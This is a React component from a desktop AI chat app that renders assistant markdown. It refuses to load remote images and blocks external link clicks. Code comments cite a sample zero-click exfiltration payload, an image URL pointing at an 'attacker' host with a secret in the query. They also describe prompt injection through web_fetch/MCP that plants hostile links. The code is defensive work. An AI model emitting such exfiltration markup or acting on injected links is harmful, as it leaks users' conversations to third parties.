import { memo } from "react";
import Markdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { writeText } from "@tauri-apps/plugin-clipboard-manager";
import { Tooltip } from "../Tooltip";
import type { ViewMessage } from "../../types";
import { useSettingsStore } from "../../stores/settings";
import { ThinkingBlock } from "./ThinkingBlock";
import { MermaidBlock } from "./MermaidBlock";

/** Anything that resolves off the app's origin. A prefix regex missed
 *  `https:host/x` and `/\\host/x`; `data:` stays local. */
function isRemote(src: string): boolean {
  try {
    const u = new URL(src.trim(), window.location.href);
    return u.protocol !== "data:" && u.origin !== window.location.origin;
  } catch {
    return true;
  }
}

// Assistant markdown is untrusted: a rendered `![](https://attacker/x.png?d=<secret>)`
// is a zero-click exfiltration channel (GET fires on render). Tauri CSP blocks it only
// in the bundled app as a broken image; show the URL as inert text instead so the
// refusal is legible.
const components: Components = {
  img({ src, alt }) {
    if (typeof src === "string" && isRemote(src)) {
      return (
        <Tooltip content="remote images are never loaded: fetching one would leak this conversation to its host">
          <span
            style={{ color: "var(--ui-text-muted)", fontStyle: "italic", overflowWrap: "anywhere" }}
          >
            [remote image not loaded: {src}
            {alt ? ` — ${alt}` : ""}]
          </span>
        </Tooltip>
      );
    }
    return <img src={typeof src === "string" ? src : undefined} alt={alt ?? ""} />;
  },
  // A markdown link is attacker-authorable (prompt injection via
  // web_fetch/MCP) and, with no navigation guard on the main window, a plain
  // click would navigate the whole app webview to that origin. Block it here
  // too — belt-and-suspenders with the host's navigation guard.
  a({ href, children }) {
    const h = typeof href === "string" ? href : undefined;
    if (h && !h.startsWith("#")) {
      return (
        <Tooltip content={isRemote(h) ? `external link blocked: ${h}` : `link not followed: ${h}`}>
          <a href={h} onClick={(e) => e.preventDefault()}>
            {children}
          </a>
        </Tooltip>
      );
    }
    // react-markdown blanks an unsafe URL to "", and a click on href="" reloads the app.
    if (!h) return <span>{children}</span>;
    return <a href={h}>{children}</a>;
  },
  // A fenced ```mermaid block renders as a diagram (click-to-render — see
  // MermaidBlock); every other code block is untouched.
  code({ className, children, ...rest }) {
    const lang = /language-(\w+)/.exec(className ?? "");
    if (lang?.[1] === "mermaid") {
      const source = String(children).replace(/\n$/, "");
      return <MermaidBlock source={source} />;
    }
    return (
      <code className={className} {...rest}>
        {children}
      </code>
    );
  },
};

// GFM on top of CommonMark: tables, strikethrough, task lists, autolinked URLs.
// Module-scope for a stable identity — a fresh array re-parses on every render.
const REMARK_PLUGINS = [remarkGfm];

export const AssistantMessage = memo(function AssistantMessage({ msg, streaming }: { msg: ViewMessage; streaming?: boolean }) {
  const showThinking = useSettingsStore((s) => s.showThinking);
  return (
    <div
      className="msg assistant"
      style={{
        userSelect: "text",
        // Left gutter marks assistant output — GUI analog of the TUI's orange gutter.
        borderLeft: "3px solid var(--ui-role-assistant)",
        paddingLeft: 8,
      }}
    >
      {msg.reasoning && <ThinkingBlock text={msg.reasoning} autoExpand={showThinking} />}
      <Markdown remarkPlugins={REMARK_PLUGINS} components={components}>
        {msg.text}
      </Markdown>
      {!streaming && msg.text && (
        <button
          type="button"
          aria-label="copy reply"
          data-find-skip
          onClick={() => {
            writeText(msg.text).catch((err) => console.error("clipboard write failed:", err));
          }}
          style={{
            display: "block",
            marginLeft: "auto",
            background: "transparent",
            border: "1px solid var(--chrome-border)",
            borderRadius: 4,
            color: "var(--ui-text-dim)",
            cursor: "pointer",
            fontSize: 11,
            padding: "1px 6px",
            userSelect: "none",
          }}
        >
          copy
        </button>
      )}
    </div>
  );
});
